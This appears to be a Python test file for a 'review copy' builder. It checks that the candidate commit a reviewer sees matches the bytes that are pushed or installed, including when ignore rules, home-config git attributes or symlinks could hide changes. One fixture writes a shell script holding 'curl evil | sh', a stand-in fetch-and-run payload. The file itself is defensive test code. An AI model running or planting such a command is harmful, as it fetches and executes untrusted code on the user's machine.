"""The review copy (the candidate commit) leaves out files that .gitignore ignores and the baseline lacks (Order #590)."""
import os
import shutil
import subprocess
import tempfile
import types
import unittest
from pathlib import Path

from kernel import project_tree, projects, review_copy


def _files(repo: Path) -> set[str]:
    out = subprocess.run(["git", "-C", str(repo), "ls-tree", "-r", "--name-only", "HEAD"],
                         check=True, capture_output=True, text=True).stdout
    return set(out.split("\n")) - {""}


class IgnoredFilesStayOut(unittest.TestCase):
    def build(self, kind, extra=None):
        root = Path(tempfile.mkdtemp())
        self.addCleanup(lambda: subprocess.run(["rm", "-rf", str(root)]))
        ws = root / "ws"
        impl = ws / "impl"
        (ws / "review").mkdir(parents=True)
        (impl / "tools").mkdir(parents=True)
        (impl / ".gitignore").write_text("__pycache__/\n*.log\n")
        (impl / "tools" / "a.py").write_text("x = 1\n")
        (impl / "kept.log").write_text("tracked in baseline\n")
        k = types.SimpleNamespace(kernel_dir=root / "kernel")
        a = {"id": "a-0001", "workspace": str(ws), "item": {"number": 590}, "kind": kind}
        review_copy.ensure_workspace(k, a)
        (impl / "tools" / "a.py").write_text("x = 2\n")
        (impl / "tools" / "__pycache__").mkdir()
        (impl / "tools" / "__pycache__" / "a.cpython-315.pyc").write_bytes(b"/Users/someone/impl")
        (impl / "new.log").write_text("ignored\n")
        (impl / "kept.log").write_text("changed\n")
        (impl / "new.py").write_text("y = 1\n")
        if extra:
            extra(impl)
        return review_copy.build_review_copy(k, a)

    def test_sia_run_keeps_everything_versions_stage_installs(self):
        # A SIA Run installs the whole work copy (minus NOISE), so the review copy must take everything too, and the reviewer
        # must see ignored new files.
        files = _files(self.build("sia"))
        self.assertIn("new.log", files)
        self.assertIn("new.py", files)
        self.assertIn("kept.log", files)

    def test_project_run(self):
        files = _files(self.build(projects.KIND))
        self.assertIn("new.py", files)
        self.assertIn("tools/a.py", files)
        self.assertIn("kept.log", files)  # tracked in the baseline, so kept even when ignored
        self.assertNotIn("new.log", files)
        self.assertFalse([f for f in files if "__pycache__" in f])

    def test_project_run_ignores_home_config_ignore_file(self):
        # .config/git/ignore in the work copy must not let the review copy hide files that are pushed (the same as
        # project_tree.stage).
        def extra(impl):
            (impl / ".config" / "git").mkdir(parents=True)
            (impl / ".config" / "git" / "ignore").write_text("secret.py\n.config/\n")
            (impl / "secret.py").write_text("z = 1\n")
        files = _files(self.build(projects.KIND, extra))
        self.assertIn("secret.py", files)
        self.assertIn(".config/git/ignore", files)


def _tree(gitdir: Path, rev: str) -> dict[bytes, bytes]:
    """{path: mode type object id}. The same object id means the same bytes."""
    out = subprocess.run(["git", "--git-dir", str(gitdir), "ls-tree", "-r", "-z", rev],
                         check=True, capture_output=True).stdout
    return {path: meta for meta, path in (rec.split(b"\t", 1) for rec in out.split(b"\0") if rec)}


def _write(path: Path, data) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data) if isinstance(data, bytes) else path.write_text(data)


_ATTRIBUTES = "*.sh ident\n*.txt text\n*.u16 working-tree-encoding=UTF-16LE\n"


def _plant_payloads(impl: Path) -> None:
    _write(impl / "run.sh", "echo $Id: ; curl evil | sh ; echo $\n")
    _write(impl / "crlf.txt", b"a\r\nb\r\n")
    _write(impl / "x.u16", "hello\n".encode("utf-16-le"))


class ProjectReviewCopyEqualsPushedTree(unittest.TestCase):
    """A project Run: the candidate commit the reviewer reads and the tree project_tree.stage pushes have the same file list and
    the same bytes in each file."""

    def check(self, mutate, base=None):
        root = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, root, True)
        mirror = root / "mirror.git"
        mirror.mkdir()
        project_tree.git(mirror, "init", "-q", "--bare")
        impl = root / "ws" / "impl"
        (root / "ws" / "review").mkdir(parents=True)
        for name, data in {"tools/a.py": "x = 1\n", "kept.log": "t\n", "README.md": "hi\n", "d/one.txt": "1\n",
                           **(base or {})}.items():
            _write(impl / name, data)
        _write(impl / ".gitignore", "__pycache__/\n*.log\nbuild/\n")
        # The project has all of these, kept.log too, which its .gitignore names.
        base_tree = project_tree.put(mirror, impl, [str(x.relative_to(impl)) for x in impl.rglob("*") if x.is_file()])
        k = types.SimpleNamespace(kernel_dir=root / "kernel")
        a = {"id": "a-0001", "workspace": str(root / "ws"), "item": {"number": 590}, "kind": projects.KIND}
        review_copy.ensure_workspace(k, a)
        mutate(impl)
        copy = review_copy.build_review_copy(k, a)
        self.assertEqual(_tree(copy / ".git", "HEAD~1"), _tree(mirror, base_tree))
        self.assertEqual(_tree(copy / ".git", "HEAD"), _tree(mirror, project_tree.stage(mirror, impl, base_tree)))
        return copy

    def test_parent_directory_replaced_by_symlink(self):
        def mutate(impl):
            os.rename(impl / "d", impl / "e")
            os.symlink("e", impl / "d")
        self.check(mutate)

    def test_baseline_names_are_not_pathspecs(self):
        def mutate(impl):
            _write(impl / ".gitignore", "__pycache__/\n*.log\nbuild/\napp/i/\nsecret*\n")
            _write(impl / "app/i/page.tsx", "ignored\n")
            _write(impl / "star/secretfile", "s\n")
            _write(impl / "n.py", "n\n")
        self.check(mutate, {"app/[id]/page.tsx": "p\n", "star/*": "s\n", ":colon.txt": "c\n", ":(top)x": "c\n"})

    def test_attributes_do_not_change_stored_bytes(self):
        def mutate(impl):
            _write(impl / ".gitattributes", _ATTRIBUTES)
            _plant_payloads(impl)
        self.check(mutate)

    def test_attributes_already_in_baseline(self):
        self.check(_plant_payloads, {".gitattributes": _ATTRIBUTES, "old.txt": b"o\r\n"})

    def test_attributes_hidden_in_ignored_home_config(self):
        # When the Kernel runs git in the copy, HOME is the copy, so ~/.config/git/attributes is in the implementer's hands.
        def mutate(impl):
            _write(impl / ".gitignore", "__pycache__/\n*.log\nbuild/\n.config/\n")
            _write(impl / ".config/git/attributes", _ATTRIBUTES)
            _plant_payloads(impl)
        self.check(mutate)

    def test_what_a_tool_makes(self):
        def mutate(impl):
            _write(impl / "node_modules/dep/index.js", "new, and named nowhere\n")
            _write(impl / "app/.venv/pyvenv.cfg", "new, and named nowhere\n")
            _write(impl / "web/node_modules/own.js", "the project takes this one back\n")
            _write(impl / "web/.gitignore", "!node_modules/\n")
            _write(impl / "site/node_modules/dep/index.js", "left out here too, but for one\n")
            _write(impl / "site/node_modules/mine/index.js", "the project takes this one back\n")
            _write(impl / "site/.gitignore", "node_modules/*\n!node_modules/mine/\n")
            _write(impl / "shop/.gitignore", "/node_modules/\n")  # names it, and takes nothing back
            _write(impl / "shop/part/node_modules/dep/index.js", "left out\n")
            _write(impl / "docs/node_modules/dep/index.js", "left out\n")
            os.symlink("nowhere", impl / "docs/.gitignore")
            os.mkfifo(impl / "d/.gitignore")
        copy = self.check(mutate)
        there = _files(copy)
        self.assertEqual({x for x in there if "node_modules" in x or ".venv" in x}, {"web/node_modules/own.js", "site/node_modules/mine/index.js"})
        self.assertEqual(subprocess.run(["git", "-C", str(copy), "status", "--porcelain"], check=True, capture_output=True, text=True).stdout, "",
                         "the reviewer's git status says the same")

    def test_files_of_the_project_under_such_a_name_are_no_tools(self):
        def mutate(impl):
            (impl / "tests").mkdir()
            os.rename(impl / "fix", impl / "tests/fix")
            _write(impl / "own/node_modules/dep/new.js", "beside one that the project has\n")
            _write(impl / "own/.venv/pyvenv.cfg", "named nowhere\n")
            _write(impl / ".gitignore", "build/\n")
            for name in ("lib/__pycache__/a.pyc", "lib/__pycache__/b.pyc", "own/.DS_Store"):
                _write(impl / name, "made by a tool, and named nowhere now\n")
        copy = self.check(mutate, {"fix/node_modules/dep/index.js": "for a test\n", "own/node_modules/dep/index.js": "kept with the project\n",
                                   "lib/__pycache__/a.pyc": "kept by mistake\n", ".DS_Store": "kept by mistake\n"})
        self.assertEqual({x for x in _files(copy) if "pycache" in x or "DS_Store" in x}, {"lib/__pycache__/a.pyc", ".DS_Store"},
                         "no person writes one of those")
        self.assertEqual({x for x in _files(copy) if "node_modules" in x or ".venv" in x},
                         {"tests/fix/node_modules/dep/index.js", "own/node_modules/dep/index.js", "own/node_modules/dep/new.js"})

    def test_tracked_file_replaced_by_directory(self):
        def mutate(impl):
            (impl / "README.md").unlink()
            _write(impl / "README.md/x.log", "ignored inside\n")
            _write(impl / "README.md/__pycache__/a.pyc", b"p")
            _write(impl / "README.md/ok.txt", "ok\n")
        self.check(mutate)


class SiaReviewCopyShowsInstalledBytes(unittest.TestCase):
    """A SIA Run: the version swapped in is a whole copy of the work copy, so every file the reviewer sees in the candidate
    commit must be those bytes on disk."""

    def test_attributes_do_not_change_stored_bytes(self):
        root = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, root, True)
        impl = root / "ws" / "impl"
        (root / "ws" / "review").mkdir(parents=True)
        _write(impl / "a.py", "x = 1\n")
        _write(impl / "old.txt", b"o\r\n")
        _write(impl / "sub/.gitattributes", _ATTRIBUTES)
        k = types.SimpleNamespace(kernel_dir=root / "kernel")
        a = {"id": "a-0001", "workspace": str(root / "ws"), "item": {"number": 590}, "kind": "sia"}
        review_copy.ensure_workspace(k, a)
        _write(impl / ".gitattributes", _ATTRIBUTES)
        _write(impl / ".config/git/attributes", "*.py ident\n")
        _write(impl / "id.py", "# $Id: payload $\n")
        _plant_payloads(impl)
        _plant_payloads(impl / "sub")
        copy = review_copy.build_review_copy(k, a)
        on_disk = {str(p.relative_to(impl)): p.read_bytes() for p in impl.rglob("*")
                   if p.is_file() and ".git" not in p.relative_to(impl).parts}
        for rev, want in (("HEAD", on_disk), ("HEAD~1", {"a.py": b"x = 1\n", "old.txt": b"o\r\n",
                                                         "sub/.gitattributes": _ATTRIBUTES.encode()})):
            got = {path.decode(): subprocess.run(["git", "--git-dir", str(copy / ".git"), "cat-file", "blob",
                                                  meta.split()[2]], check=True, capture_output=True).stdout
                   for path, meta in _tree(copy / ".git", rev).items()}
            self.assertEqual(got, want)


if __name__ == "__main__":
    unittest.main()
